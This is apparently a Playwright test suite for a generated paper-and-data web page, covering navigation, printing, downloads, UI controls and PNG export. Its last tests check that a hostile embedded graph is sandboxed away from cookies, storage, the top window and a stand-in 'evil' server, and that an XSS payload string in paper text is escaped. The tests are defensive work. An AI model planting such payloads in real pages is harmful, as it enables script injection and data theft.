          await until(() => page.locator('.q-toc [aria-current="true"]').getAttribute("href"), (value) => value === current, `${href} to be marked`);
          assert.equal(await page.locator(".q-toc__group a[data-current]").textContent(), expected === "preprint" ? "Publication" : "Data");
          assert.ok(await page.locator(href).evaluate((node) => { const { top, bottom } = node.getBoundingClientRect(); return top < innerHeight && bottom > 0; }), `${href} is on screen`);
          if (device === "phone") assert.equal(await page.locator(".q-toc__body").isVisible(), false, "the drawer closes");
        }
        assert.deepEqual(outside, []);
        assert.deepEqual(errors, []);
        await tab.close();
      });

      test(`figures have room inside their frame: ${device}, ${colorScheme}`, async () => {
        const { page, context: tab } = await open("/culex-repo/#g-absence-tests", { viewport, colorScheme, still: true });
        await graph(page, "absence-tests");
        await page.evaluate("globalThis.__name = (value) => value"); // esbuild wraps the named function below in it
        const inset = await page.locator("#g-absence-tests").evaluate((figure) => {
          const frame = figure.getBoundingClientRect();
          const read = (selector: string) => { const node = figure.querySelector(selector)!; const range = document.createRange(); range.selectNodeContents(node); return range.getBoundingClientRect(); };
          const plot = figure.querySelector("iframe")!.getBoundingClientRect();
          const box = figure.querySelector(".q-graph__box")!.getBoundingClientRect();
          return { top: read(".q-graph__head").top - frame.top, title: read(".q-graph__title").left - frame.left, caption: read(".q-graph__caption").left - frame.left, left: plot.left - frame.left, right: frame.right - plot.right, above: plot.top - box.top, below: box.bottom - plot.bottom };
        });
        const [text, side] = device === "phone" ? [16, 12] : [24, 24];
        assert.ok(inset.top >= 20 && inset.title >= text && inset.caption >= text && inset.left >= side && inset.right >= side && inset.above >= 24 && inset.below >= 24, JSON.stringify(inset));
        assert.equal(await page.evaluate(() => document.documentElement.scrollWidth - innerWidth), 0);
        await tab.close();
      });
    }
  }

  test("an address leads to its place, also by its other names", async () => {
    const marked = (page: Page, current: string, what: string) => until(() => page.locator('.q-toc [aria-current="true"]').getAttribute("href"), (value) => value === current, `${what} to be marked`);
    const group = (page: Page) => page.locator("html").getAttribute("data-view");
    // As the page is opened.
    for (const [address, place, expected, current] of [
      ["", null, "preprint", "#s-abstract"], ["#gone", null, "preprint", "#s-abstract"], ["#%E0%A4%A", null, "preprint", "#s-abstract"], ["?view=other", null, "preprint", "#s-abstract"],
      ["#s-results-synteny", "#s-results-synteny", "preprint", "#s-results-synteny"], ["#view=data", "#data", "data", "#visualise"], ["?view=data", "#data", "data", "#visualise"],
      ["#fig-synteny-dotplots", "#g-synteny-dotplots", "data", "#g-synteny-dotplots"], ["#t-d_statistics", "#t-d_statistics", "data", "#t-d_statistics"], ["#citation", "#data-citation", "data", "#data-citation"],
    ] as const) {
      const { page, errors, context: tab } = await open(`/culex-repo/${address}`, { still: true });
      if (place) await landed(page, place);
      else assert.equal(await page.evaluate(() => scrollY), 0, address);
      await marked(page, current, address);
      assert.equal(await group(page), expected, address);
      assert.deepEqual(errors, [], address);
      await tab.close();
    }
    // On the open page, as a link in a host's own frame or a reader's edit gives it.
    const { page, errors, context: tab } = await open("/culex-repo/", { still: true });
    for (const [hash, place, expected, current] of [
      ["#data", "#data", "data", "#visualise"], ["#publication", "#preprint", "preprint", "#s-abstract"], ["#view=data", "#data", "data", "#visualise"], ["#preprint", "#preprint", "preprint", "#s-abstract"],
      ["#visualise", "#visualise", "data", "#visualise"], ["#s-results-synteny", "#s-results-synteny", "preprint", "#s-results-synteny"], ["#figures", "#visualise", "data", "#visualise"],
      ["#g-synteny-dotplots", "#g-synteny-dotplots", "data", "#g-synteny-dotplots"], ["#fig-absence-tests", "#g-absence-tests", "data", "#g-absence-tests"],
      ["#tables", "#data-tables", "data", "#data-tables"], ["#files", "#data-files", "data", "#data-files"], ["#citation", "#data-citation", "data", "#data-citation"], ["#ai", "#data-ai", "data", "#data-ai"],
    ] as const) {
      await page.evaluate((to) => { location.hash = to; }, hash);
      await marked(page, current, hash);
      await landed(page, place);
      assert.equal(await group(page), expected, hash);
    }
    assert.deepEqual(errors, []);
    await tab.close();
  });

  test("the paper scrolls on into the data, and the sidebar follows through both", async () => {
    const { page, errors, context: tab } = await open("/culex-repo/", { still: true });
    const seen = await page.evaluate(async () => {
      const steps: { group: string; view: string; current: string; marked: number; order: number }[] = [];
      const links = [...document.querySelectorAll<HTMLAnchorElement>(".q-toc__body a")];
      for (;;) {
        for (let i = 0; i < 2; i += 1) await new Promise(requestAnimationFrame);
        const current = document.querySelectorAll<HTMLAnchorElement>('.q-toc [aria-current="true"]');
        steps.push({
          group: document.querySelector(".q-toc__group a[data-current]")!.textContent!, view: document.documentElement.dataset.view!,
          current: current[0]!.hash, marked: current.length, order: links.indexOf(current[0]!),
        });
        if (innerHeight + scrollY >= document.documentElement.scrollHeight - 1) return steps;
        scrollBy(0, innerHeight * 0.75); // each step is painted, in software on CI; layout.test.ts takes small ones
      }
    });
    assert.ok(seen.every(({ marked }) => marked === 1), "one place is marked at every step");
    assert.deepEqual(seen.map(({ order }) => order), seen.map(({ order }) => order).sort((a, b) => a - b), "the mark only moves down");
    assert.deepEqual([...new Set(seen.map(({ group }) => group))], ["Publication", "Data"]);
    assert.deepEqual([...new Set(seen.map(({ view }) => view))], ["preprint", "data"]);
    const marks = seen.map(({ current }) => current);
    assert.equal(marks[0], "#s-abstract");
    assert.equal(marks.at(-1), "#data-ai");
    assert.ok(new Set(marks).size > 15, `${new Set(marks).size} places marked`);
    const [paper, data] = await page.evaluate(() => ["#preprint", "#data"].map((id) => document.querySelector(id)!.getBoundingClientRect()).map(({ top, bottom }) => [top, bottom]));
    assert.ok(data![0]! >= paper![1]! && data![0]! - paper![1]! < 200, "one follows the other");
    assert.deepEqual(errors, []);
    await tab.close();
  });

  test("graphs start as they come near, and at once where a link leads, not where a glide passes", async () => {
    const { page, errors, context: tab } = await open("/culex-repo/", { reducedMotion: "no-preference" });
    const states = () => page.locator(".q-graph__canvas").evaluateAll((all) => all.map((node) => (node as HTMLElement).dataset.state));
    assert.deepEqual(await states(), ["idle", "idle", "idle"], "far below the title");
    await page.evaluate(() => { (globalThis as any).first = new Promise((done) => new MutationObserver(([change]) => done((change!.target as Element).closest(".q-graph")!.id)).observe(document.querySelector("#data")!, { subtree: true, attributeFilter: ["data-state"] })); });
    await follow(page, "#g-synteny-dotplots");
    assert.equal(await page.evaluate(() => (globalThis as any).first), "g-synteny-dotplots");
    await landed(page, "#g-synteny-dotplots");
    await page.locator('#g-synteny-dotplots [data-state="ready"]').waitFor();
    await follow(page, "#data-ai");
    await landed(page, "#data-ai");
    await follow(page, "#preprint");
    await landed(page, "#preprint");
    assert.equal((await states())[0], "idle", "two glides went past it");
    assert.deepEqual(errors, []);
    await tab.close();

    const old = await browser.newContext({ viewport: { width: 1280, height: 900 } });
    await old.addInitScript(() => { delete (window as any).IntersectionObserver; });
    const plain = await old.newPage();
    await plain.goto(`${site}/culex-repo/`);
    await until(() => plain.locator('[data-state="ready"]').count(), (ready) => ready === 3, "every graph, without IntersectionObserver");
    await old.close();
  });

  test("the whole page prints, and a host that drops either script still shows all of it", async () => {
    const { page, context: tab } = await open("/culex-repo/");
    await page.emulateMedia({ media: "print" });
    assert.deepEqual((await outline(page)).parts, ["preprint", "data"]);
    assert.equal(await page.locator(".q-nav:visible, .q-toc:visible").count(), 0);
    assert.ok(await page.locator("#data").evaluate((node) => node.getBoundingClientRect().width > innerWidth * 0.9), "over the whole sheet");
    await page.evaluate(() => dispatchEvent(new Event("beforeprint")));
    await until(() => page.locator('[data-state="ready"]').count(), (ready) => ready === 3, "every graph");
    await tab.close();

    const html = readFileSync(join(culexOut, "index.html"), "utf8");
    const boot = /<script>[\s\S]*?<\/script>/;
    const module = /<script type="module"[\s\S]*?<\/script>/;
    for (const [name, drop] of [["boot", [boot]], ["module", [module]], ["both", [boot, module]]] as const) {
      writeFileSync(join(culexOut, `no-${name}.html`), drop.reduce((text, script) => text.replace(script, ""), html));
      const { page: bare, errors, context: other } = await open(`/culex-repo/no-${name}.html`);
      const { parts, graphs } = await outline(bare);
      assert.deepEqual([parts, graphs.length], [["preprint", "data"], 3], name);
      assert.ok(await bare.locator("#data-tables").isVisible());
      assert.deepEqual(errors, [], name);
      await other.close();
    }
  });

  test("Download Quod is in the header and in Data, on a desktop and a phone, with and without JavaScript", async () => {
    const crateDir = join(temp, "probe-crate-zip-browser");
    emitPageBundle({
      crateDir: example,
      crate: readJson(join(example, "ro-crate-metadata.json")),
      preprint: readJson(join(example, "preprint.json")),
      downloadQuod: { url: "quod.zip", size: 4_200_000 },
    }, join(temp, "site", "zip"));
    emitPageBundle({ crateDir, ...writeProbeCrate(crateDir, evil), downloadQuod: { tooLarge: true, size: 250_000_000, limit: 100_000_000 } }, join(temp, "site", "large"));
    writeFileSync(join(temp, "site", "zip", "quod.zip"), "PK");
    for (const viewport of [{ width: 1280, height: 800 }, { width: 390, height: 844 }]) {
      for (const colorScheme of ["dark", "light"] as const) {
        for (const javaScriptEnabled of [true, false]) {
          const what = `${viewport.width} ${colorScheme} js=${javaScriptEnabled}`;
          const { page, outside, errors, context: tab } = await open("/zip/", { viewport, colorScheme, javaScriptEnabled });
          const sideways = () => page.evaluate(() => document.documentElement.scrollWidth - innerWidth);
          for (const where of ["#preprint .q-pre__actions", "#data .q-data__head"]) {
            const button = page.locator(`${where} a.q-zip`);
            assert.equal(await button.isVisible(), true, `${what} ${where}`);
            const box = (await button.boundingBox())!;
            assert.ok(box.x >= 0 && box.x + box.width <= viewport.width, `${what} ${where}: ${JSON.stringify(box)}`);
            assert.equal(await sideways(), 0, `${what} ${where}`);
          }
          const [file] = await Promise.all([page.waitForEvent("download"), page.locator("#data a.q-zip").click()]);
          assert.equal(file.suggestedFilename(), `${readJson(join(example, "ro-crate-metadata.json"))["@graph"].find((e: any) => e["@id"] === "./")["quod:slug"]}.zip`);
          assert.deepEqual([outside, errors], [[], []], what);
          await tab.close();
        }
      }
      const { page, context: tab } = await open("/large/#data", { viewport });
      await page.getByText("This Quod is 250 MB (over the 100 MB zip limit)").waitFor();
      assert.equal(await page.locator("a.q-zip").count(), 0);
      assert.equal(await page.evaluate(() => document.documentElement.scrollWidth - innerWidth), 0);
      await tab.close();
    }
  });

  test("without JavaScript the sidebar is unfolded and the whole page can be read", async () => {
    for (const viewport of [{ width: 1280, height: 800 }, { width: 390, height: 844 }]) {
      const { page, context: tab } = await open("/culex-repo/", { javaScriptEnabled: false, viewport });
      assert.deepEqual((await outline(page)).parts, ["preprint", "data"]);
      assert.equal(await page.locator(".q-toc__fold:visible, .q-toc__toggle:visible, .q-toc__top:visible").count(), 0);
      const link = page.locator('.q-toc__item[href="#t-inversions"]');
      assert.ok(await link.isVisible());
      await link.click();
      assert.match(page.url(), /#t-inversions$/);
      assert.ok(await page.locator("#t-inversions").evaluate((node) => { const { top } = node.getBoundingClientRect(); return top >= 0 && top < innerHeight; }));
      await tab.close();
    }
  });

  test("on a phone, links land just clear of the contents bar in every part", async () => {
    const { page, errors, context: tab } = await open("/culex-repo/", { viewport: { width: 390, height: 844 }, isMobile: true, hasTouch: true, still: true });
    const links = await page.locator('.q-toc__body a[href^="#"]').evaluateAll((all) => all.map((link) => link.getAttribute("href")!));
    const table = links.find((hash) => hash.startsWith("#t-"))!;
    const section = links.filter((hash) => hash.startsWith("#s-"))[2]!;
    const gap = () => page.evaluate(() => document.getElementById(location.hash.slice(1))!.getBoundingClientRect().top - document.querySelector(".q-toc__toggle")!.getBoundingClientRect().bottom);
    const clear = (value: number) => value >= 8 && value <= 24;
    for (const hash of ["#g-shared-alleles", "#g-absence-tests", section, table]) {
      assert.ok(links.includes(hash), hash);
      await page.goto("about:blank");
      await page.goto(`${site}/culex-repo/${hash}`);
      await until(gap, clear, `${hash} below the bar on load`);
      await page.evaluate(() => scrollTo(0, 0));
      await follow(page, hash);
      await until(gap, clear, `${hash} below the bar after a tap`);
    }
    assert.deepEqual(errors, []);
    await tab.close();
  });

  test("a graph gets its declared inputs, the libraries, theme and size", async () => {
    const { page, context: tab } = await open("/probe/#g-probe");
    const frame = await graph(page, "probe");
    const given = await context(frame);
    assert.deepEqual(given.files, NEWICK);
    assert.deepEqual(given.tables, ["points"]);
    assert.deepEqual(given.rows, [{ name: 'a, "b"', x: 1.5, n: 3, ok: true }, { name: null, x: null, n: -2, ok: false }]);
    assert.deepEqual(given.libs, ["function", "function", "169", "function"]);
    assert.deepEqual([given.mode, given.bg, given.embed, given.compact], ["dark", "#121418", false, false]);
    assert.equal(given.height, 500); // clamp(320px, 100svh - 400px, 640px) at 900px

    await page.locator(".q-nav__theme").click();
    const light = await until(() => context(frame), (value) => value.mode === "light", "the light theme");
    assert.deepEqual([light.bg, light.categorical[0], light.rows.length], ["#ffffff", "#7d9a05", 2]);

    await page.setViewportSize({ width: 700, height: 1200 });
    const small = await until(() => context(frame), (value) => value.width < 700, "the resize");
    assert.deepEqual([small.compact, small.height, small.mode], [small.width < 640, 640, "light"]);
    await tab.close();
  });

  test("a figure's own theme switch changes that figure, until the page's switch sets them all", async () => {
    const { page, context: tab } = await open("/probe/#g-probe");
    const frame = await graph(page, "probe");
    const html = page.locator("html");
    const section = page.locator("#g-probe");
    await section.locator('[data-action="theme"]').click();
    const light = await until(() => context(frame), (value) => value.mode === "light", "the figure's light theme");
    assert.equal(light.bg, "#ffffff");
    assert.deepEqual([await html.getAttribute("data-theme"), await section.getAttribute("data-theme")], ["dark", "light"]);
    await page.locator(".q-nav__theme").click();
    await page.locator(".q-nav__theme").click();
    await until(() => context(frame), (value) => value.mode === "dark", "the page's dark theme");
    assert.deepEqual([await html.getAttribute("data-theme"), await section.getAttribute("data-theme")], ["dark", null]);
    await tab.close();
  });

  test("contents links move the page and the keyboard, and Back returns", async () => {
    const { page, context: tab, errors } = await open("/culex-repo/");
    const link = page.locator(".q-toc__link:visible").nth(3);
    const hash = (await link.getAttribute("href"))!;
    await link.click();
    const at = () => page.evaluate(() => ({ hash: location.hash, y: scrollY, focus: `#${document.activeElement!.id}`, current: document.querySelector('.q-toc [aria-current="true"]')?.getAttribute("href") }));
    const there = await until(at, (value) => value.focus === hash, "the section");
    assert.ok(there.y > 0);
    assert.deepEqual([there.hash, there.current], [hash, hash]);
    await page.goBack();
    await until(at, (value) => value.hash === "" && value.y === 0, "the top again");
    await page.evaluate(() => scrollTo(0, 3000));
    await page.locator(".q-toc__top").click();
    await until(at, (value) => value.y === 0 && value.current === "#s-abstract", "the first section");
    assert.deepEqual(errors, []);
    await tab.close();
  });

  test("a resize waits while a field in the graph has focus", async () => {
    const { page, context: tab } = await open("/probe/#g-probe");
    const frame = await graph(page, "probe");
    const { renders } = await context(frame);
    await frame.locator("input").fill("al");
    await page.setViewportSize({ width: 1000, height: 760 });
    await page.waitForTimeout(500);
    assert.equal((await context(frame)).renders, renders);
    assert.equal(await frame.locator("input").inputValue(), "al");
    await frame.locator("input").blur();
    const after = await until(() => context(frame), (value) => value.renders > renders, "the redraw after blur");
    assert.equal(after.height, 360);
    await tab.close();
  });

  test("hovering or tapping a mark shows the tooltip as plain text", async () => {
    const mouse = await open("/probe/#g-probe");
    let frame = await graph(mouse.page, "probe");
    await frame.locator("#mark").hover();
    await frame.locator(".qk-tip").waitFor(); // it is drawn in the next frame
    assert.equal(await frame.locator(".qk-tip").innerText(), "Readout\n<b>text only</b>");
    await mouse.page.mouse.move(5, 5);
    await frame.locator(".qk-tip").waitFor({ state: "hidden" });
    await mouse.context.close();

    const touch = await open("/probe/#g-probe", { viewport: { width: 375, height: 812 }, isMobile: true, hasTouch: true });
    frame = await graph(touch.page, "probe");
    await frame.locator("#mark").tap();
    await frame.locator(".qk-tip").waitFor();
    await touch.page.waitForTimeout(200);
    assert.ok(await frame.locator(".qk-tip").isVisible(), "stays after the finger lifts");
    await frame.locator(".qk-hint").tap();
    await frame.locator(".qk-tip").waitFor({ state: "hidden" });
    await touch.context.close();
  });

  test("a tooltip over dense marks is drawn once per frame, where the pointer last was", async () => {
    const { page, errors, context: tab } = await open("/probe/#g-probe");
    const frame = await graph(page, "probe");
    await frame.locator("#mark").hover();
    await frame.locator(".qk-tip").waitFor();
    await frame.locator("#mark").evaluate(() => { (globalThis as any).__name = (value: unknown) => value; }); // as in exportPng
    const seen = await frame.locator("#mark").evaluate(async (mark) => {
      const tip = document.querySelector<HTMLElement>(".qk-tip")!;
      const root = tip.parentElement!;
      const counts = { boxes: 0, sizes: 0, rows: 0, hidden: 0 };
      const read = root.getBoundingClientRect.bind(root);
      root.getBoundingClientRect = () => { counts.boxes += 1; return read(); };
      Object.defineProperty(tip, "offsetWidth", { get() { counts.sizes += 1; return 100; } });
      const watch = new MutationObserver((changes) => {
        for (const { type } of changes) counts[type === "childList" ? "rows" : "hidden"] += 1;
      });
      watch.observe(tip, { childList: true, attributes: true, attributeFilter: ["hidden"] });
      const at = mark.getBoundingClientRect();
      const send = (type: string, x: number) => mark.dispatchEvent(new PointerEvent(type, { bubbles: type === "pointermove", clientX: x, clientY: at.top + 5, pointerType: "mouse" }));
      const paint = () => new Promise(requestAnimationFrame);
      for (let frames = 0; frames < 3; frames += 1) {
        // Leaving one mark for the next hides and shows the tooltip within a frame.
        for (let i = 0; i < 100; i += 1) { send("pointerleave", at.left + i); send("pointermove", at.left + i / 10); }
        await paint();
        await paint();
      }
      const left = tip.getBoundingClientRect().left - at.left;
      send("pointermove", at.left);
      send("pointerleave", at.left);
      const before = tip.hidden;
      await paint();
      await paint();
      return { ...counts, left: Math.round(left * 10) / 10, before, after: tip.hidden };
    });
    assert.deepEqual(seen, { boxes: 0, sizes: 0, rows: 0, hidden: 1, left: 23.9, before: false, after: true });
    assert.deepEqual(errors, []);
    await tab.close();
  });

  test("kit.ui controls work by pointer and keyboard", async () => {
    const { page, errors, context: tab } = await open("/probe/#g-probe", { viewport: { width: 1280, height: 720 } });
    const frame = await graph(page, "probe");
    const log = async () => JSON.parse((await frame.locator("#log").textContent()) || "[]");
    const trigger = frame.locator(".qk-select-btn");
    const list = frame.locator(".qk-select [role=listbox]");
    const isOpen = () => trigger.getAttribute("aria-expanded");
    assert.equal(await trigger.innerText().then((text) => text.replace(/\s+/g, " ")), "Pick Option 3");
    assert.deepEqual(await log(), [], "setValue does not call onChange");

    await trigger.click();
    const [menu, view] = await list.evaluate((node) => [node.getBoundingClientRect().toJSON(), { width: innerWidth, height: innerHeight }]);
    assert.ok(menu.top >= 0 && menu.left >= 0 && menu.bottom <= view.height && menu.right <= view.width, "the menu stays in view");
    await list.getByRole("option", { name: "Option 1", exact: true }).click();
    assert.deepEqual(await log(), [["select", 1]]);

    await trigger.press("ArrowDown");
    await page.keyboard.press("ArrowDown");
    await page.keyboard.press("ArrowDown");
    const active = await list.getAttribute("aria-activedescendant");
    assert.equal(await frame.locator(`#${active}`).innerText(), "Option 3");
    await page.keyboard.press("Enter");
    assert.deepEqual((await log()).at(-1), ["select", 3]);
    await trigger.press("ArrowDown");
    await page.keyboard.press("End");
    await page.keyboard.press("Escape");
    assert.equal(await isOpen(), "false");
    assert.equal(await trigger.evaluate((node) => node === document.activeElement), true);
    assert.equal((await log()).length, 2, "Escape changes nothing");
    await trigger.click();
    const canvas = (await page.locator("#g-probe iframe").boundingBox())!;
    await page.mouse.click(canvas.x + canvas.width - 5, canvas.y + canvas.height - 5);
    assert.equal(await isOpen(), "false", "a click outside closes the menu");
    await trigger.click();
    await page.locator("#g-probe-title").click();
    await until(isOpen, (value) => value === "false", "a click on the page to close the menu");

    const [first, second] = [frame.getByRole("radio", { name: "Aa" }), frame.getByRole("radio", { name: "Bb" })];
    await second.click();
    assert.deepEqual((await log()).at(-1), ["segmented", "b"]);
    assert.equal(await second.getAttribute("aria-checked"), "true");
    await second.press("ArrowLeft");
    assert.deepEqual((await log()).at(-1), ["segmented", "a"]);
    assert.equal(await first.getAttribute("aria-checked"), "true");

    await frame.getByRole("switch", { name: "Marks" }).click();
    assert.deepEqual((await log()).at(-1), ["toggle", false]);

    const field = frame.getByRole("combobox", { name: "Find a gene" });
    await field.pressSequentially("al");
    assert.equal(await field.getAttribute("aria-expanded"), "false");
    await field.pressSequentially("p");
    assert.equal(await frame.locator(".qk-search [role=option]").count(), 2);
    await field.press("ArrowDown");
    await field.press("Enter");
    assert.deepEqual((await log()).at(-1), ["search", "alpha2"]);

    await page.locator('#g-probe [data-action="reset"]').click();
    await until(log, (value) => value.at(-1)[0] === "reset", "reset");
    assert.equal(await frame.locator(".qk-bar:not([data-export-ignore])").count(), 0);
    assert.deepEqual(errors, []);
    await tab.close();
  });

  test("PNG export from SVG has the title, graph and footer, without ignored elements", async () => {
    const { page, outside, context: tab } = await open("/probe/#g-probe");
    await graph(page, "probe");
    const png = await exportPng(page, "probe", [[0.5, 110 / 500]]);
    assert.equal(png.name, "culex-pipiens-pangenome-probe.png");
    assert.equal(png.width, 2304);
    assert.equal(png.background, "18,20,24");
    assert.ok(png.title > 500 && png.body > 5000 && png.footer > 500, JSON.stringify(png));
    assert.deepEqual(png.points, ["255,0,0"]);
    assert.equal(png.green, 0, "data-export-ignore is dropped");
    await page.goto(`${site}/culex-repo/#g-absence-tests`);
    await graph(page, "absence-tests");
    const culex = await exportPng(page, "absence-tests", []);
    assert.ok(culex.body > 20000, JSON.stringify(culex));
    assert.deepEqual(outside, []);
    await tab.close();
  });

  test("PNG export from a WebGL canvas is not blank", async () => {
    const { page, context: tab } = await open("/probe/#g-webgl", { colorScheme: "light" });
    await graph(page, "webgl");
    const png = await exportPng(page, "webgl", [[0.5, 0.5], [0.02, 0.02]]);
    assert.deepEqual([png.width, png.background], [2304, "255,255,255"]);
    assert.deepEqual(png.points, ["255,0,0", "255,255,255"]);
    assert.ok(png.body > 20000 && png.title > 500, JSON.stringify(png));
    await tab.close();
  });

  test("a hostile graph cannot reach the page, the network, a pop-up or the top window", async () => {
    const { page, context: tab } = await open("/probe/");
    await page.evaluate(() => { document.cookie = "secret=1"; localStorage.setItem("secret", "1"); });
    await page.evaluate((url) => fetch(`${url}/control`), evil);
    assert.ok(evilHits.includes("/control"), "the other server is reachable without the sandbox");
    await page.goto(`${site}/probe/#g-hostile`);
    const frame = await graph(page, "hostile");
    assert.equal(await frame.locator("html").evaluate(() => origin), "null");
    const url = page.url();
    await frame.locator("#go").click();
    const text = await until(() => frame.locator("#results").textContent(), Boolean, "the attempts");
    const { control, ...results } = JSON.parse(text!);
    assert.equal(control, "ran");
    assert.equal(Object.keys(results).length, 16);
    for (const [name, result] of Object.entries(results)) assert.match(result as string, /^blocked: /, name);
    for (const name of ["parentDom", "parentCookie", "parentStorage", "ownCookie", "ownStorage", "topLocation", "topHref"]) assert.equal(results[name], "blocked: SecurityError", name);
    await page.waitForTimeout(300);
    assert.equal(page.url(), url);
    assert.equal(tab.pages().length, 1);
    assert.deepEqual(evilHits.filter((hit) => hit !== "/control"), []);
    await tab.close();
  });

  test("a graph that navigates its own iframe is stopped before any request leaves", async () => {
    const { page, context: tab } = await open("/probe/#g-runaway");
    const frame = await graph(page, "runaway");
    await frame.locator("#go").click();
    await page.locator('#g-runaway [data-state="error"]').waitFor();
    assert.match(await page.locator("#g-runaway .q-graph__status").innerText(), /tried to leave its sandbox/);
    assert.equal(await page.locator("#g-runaway iframe").count(), 0);
    assert.ok(!evilHits.some((hit) => hit.startsWith("/self")));
    await tab.close();
  });

  test("a graph that throws says so, as text, and leaves the page working", async () => {
    const { page, context: tab } = await open("/probe/#g-broken");
    await graph(page, "broken", "error");
    assert.equal(await page.locator("#g-broken .q-graph__status").innerText(), "This graph could not be drawn: <b>bad</b> data");
    await graph(page, "probe");
    await tab.close();
  });

  for (const [id, original] of [["syntax", /Unexpected|Unterminated|expected/i], ["nodefault", /no default render\(\) export/]] as const) {
    test(`a graph that cannot load (${id}) keeps its error across theme and size changes`, async () => {
      const { page, context: tab, errors } = await open(`/probe/#g-${id}`);
      await graph(page, id, "error");
      const status = page.locator(`#g-${id} .q-graph__status`);
      const message = await status.innerText();
      assert.match(message, original);
      const logged = errors.length;

      const frame = page.frameLocator(`#g-${id} iframe`);
      const scheme = () => frame.locator("html").evaluate((html) => html.style.colorScheme);
      await page.locator(".q-nav__theme").click();
      await until(scheme, (value) => value === "light", "the light theme");
      await page.setViewportSize({ width: 700, height: 1200 });
      await page.waitForTimeout(500); // past the frame's resize debounce

      assert.equal(await status.innerText(), message);
      // Other graphs on the page redraw too, and the one that throws logs again: only a TypeError is ours.
      assert.deepEqual(errors.slice(logged).filter((error) => error.includes("TypeError")), []);
      await tab.close();
    });
  }

  test("paper text is escaped, figures embed, and repeated headings keep their own anchors", async () => {
    const { page, outside, errors, context: tab } = await open("/probe/");
    assert.equal(await page.locator("#paper-title").innerText(), 'A <i>title</i> & "quotes"');
    assert.equal(await page.locator("#preprint img").count(), 1);
    assert.match(await page.locator("#preprint").innerText(), /<img src=x onerror=alert\(1\)>/);
    await page.locator("#preprint img").scrollIntoViewIfNeeded();
    await until(() => page.locator("#preprint img").evaluate((image: HTMLImageElement) => image.naturalWidth), (width) => width === 40, "the figure");
    assert.equal(await page.locator("#s-synteny, #s-synteny-2").count(), 2);
    assert.deepEqual(await page.locator(".q-toc__link").allTextContents(), ["Abstract", "Introduction", "Aim", "Synteny", "Synteny", "Figures", "Funding", "References"]);
    assert.equal(await page.locator('link[rel="canonical"]').getAttribute("href"), "https://example.org/probe/");
    assert.match((await page.locator("#prompt").textContent())!, /About A <i>title<\/i> & "quotes" \{\{unknown\}\}/);
    assert.deepEqual(outside, []);
    assert.deepEqual(errors, []);
    await tab.close();
  });
});
